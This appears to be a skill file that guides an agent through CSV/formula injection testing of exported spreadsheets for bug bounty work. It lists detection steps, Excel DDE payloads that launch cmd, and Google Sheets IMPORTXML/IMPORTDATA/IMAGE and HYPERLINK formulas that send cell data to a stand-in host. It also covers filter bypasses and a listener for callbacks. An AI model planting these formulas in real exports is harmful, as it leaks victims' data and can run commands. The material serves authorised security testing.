---
name: csv-injection
description: "CSV / formula injection testing. Use when user input lands in an exported CSV/XLSX (reports, invoices, user lists) that a victim opens in Excel/Sheets."
metadata:
  user-invocable: "true"
---

# CSV Injection (Formula Injection)

## Shortcut
Put a formula in any field that gets exported (name, address, note). Start the value with `=`, `+`, `-`, `@` (or tab/CR before `=`). Find the export that someone ELSE opens: an admin's user list, orders, an audit log. Download it and look at the raw file: does the cell begin with your sign?

## Detection
- Submit `=1+1` in an exported field; open the CSV — if the cell shows `2`, formulas execute.
- In the middle of a row: `foo","=1+1` opens a new cell if quotes are not doubled. Look at the raw file, not at the page.
- `=HYPERLINK("https://YOURS/?d="&A2,"click")`: a click sends the neighbour cell. Works in Excel and Sheets, needs the click.

## Payloads
Excel DDE. Starting programs this way is off by default in supported versions since January 2022 (ADV170021), so don't promise code execution:
```
=cmd|'/C calc'!A0
@SUM(1+1)*cmd|'/C calc'!A0
```
Google Sheets: blocked until someone who may edit clicks "Allow access":
```
=IMPORTXML("https://YOURS/?d="&CONCATENATE(A1:A50),"//a")
=IMPORTDATA("https://YOURS/?leak")
=IMAGE("https://YOURS/?"&A1)
```
Filter-bypass obfuscation (null/whitespace between letters, prefix math):
```
=AAAA+BBBB-CCCC&cmd|'/c calc.exe'!A
```

## Bypasses
- Leading-char filter: prefix with a neutral char that the sheet still evaluates (e.g. `=` after a tab `0x09`, or CR).
- Quote-escape only on `=`: try `+`, `-`, `@` starters.

## Escalation & Impact
- Data of other cells goes out over a link, after a click. Code only where DDE was switched on again.

## Proof
- The raw line of the exported file with the live formula, who opens that export, and a harmless effect: `=1+1` shows 2, or the click on your link arrives with one cell of test data.

## Do not report
- Many programs refuse this class. Read their list first.
- Your own text in your own export: without a second person who opens it there is no victim.
- A `'` or a space in front of the sign: that is the protection.

## Tools
- A listener (`python3 -m http.server`) / Collaborator to catch IMPORT/IMAGE callbacks.

## References
- https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/CSV%20Injection
- https://owasp.org/www-community/attacks/CSV_Injection
